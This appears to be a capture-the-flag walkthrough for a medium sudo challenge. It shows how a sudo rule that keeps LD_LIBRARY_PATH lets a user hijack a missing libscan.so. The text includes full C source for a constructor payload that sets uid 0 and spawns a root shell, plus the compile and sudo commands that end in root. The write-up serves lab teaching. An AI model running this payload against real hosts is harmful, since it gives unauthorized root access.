* **Difficulty**: Medium
* **Categories**: SUDO
* **Description**: The user can exploit a vulnerable SUDO configuration with LD_LIBRARY_PATH.
* **Author**: malwaredetective

After logging into the target, you enumerate your SUDO privileges:

```bash
hacker@root-crawler-level-14:~$ sudo -l
Matching Defaults entries for hacker on root-crawler-level-14:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty,
    env_keep+=LD_LIBRARY_PATH

User hacker may run the following commands on root-crawler-level-14:
    (root) NOPASSWD: /usr/local/bin/cyber-assistant
```

You can run the binary `/usr/local/bin/cyber-assistant` with SUDO rights, however the most notable discovery is the presence of `LD_LIBRARY_PATH`. `LD_LIBRARY_PATH` provides a list of directories where shared libraries are searched for first. This may allow you to perform an attack similar to DLL Hijacking in Windows to escalate your privileges.

Let's analyze the binary and try to identify a shared library that we could potentially hijack. 

```bash
hacker@root-crawler-level-14:~$ sudo /usr/local/bin/cyber-assistant
Cyber Security Assistant: Starting a vulnerability scan on your localhost ...
Error loading a shared library: libscan.so: cannot open shared object file: No such file or directory
```

Reading the error message, `libscan.so` sounds like a potential target. Let's create a malicious payload that we will compile into a shared library. 

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
unsetenv("LD_LIBRARY_PATH");
setresuid(0,0,0);
system("/bin/bash -p");
}
```

Compile your payload into a shared library: `gcc -shared -fPIC /tmp/payload.c -o /tmp/libscan.so`, making sure to name it the same name as the library we are trying to hijack. 

```bash
hacker@root-crawler-level-14:/tmp$ gcc -shared -fPIC /tmp/payload.c -o /tmp/libscan.so
/tmp/payload.c: In function ‘hijack’:
/tmp/payload.c:8:1: warning: implicit declaration of function ‘setresuid’ [-Wimplicit-function-declaration]
    8 | setresuid(0,0,0);
      | ^~~~~~~~~
```

Finally, lets run our program with SUDO rights and set the `LD_LIBRARY_PATH` option pointing to a directory hosting our hijacked shared library: `sudo LD_LIBRARY_PATH=/tmp /usr/local/bin/cyber-assistant`.

```bash
hacker@root-crawler-level-14:/tmp$ sudo LD_LIBRARY_PATH=/tmp /usr/local/bin/cyber-assistant
Cyber Security Assistant: Starting a vulnerability scan on your localhost ...
root@root-crawler-level-14:/tmp# id
uid=0(root) gid=0(root) groups=0(root)
```




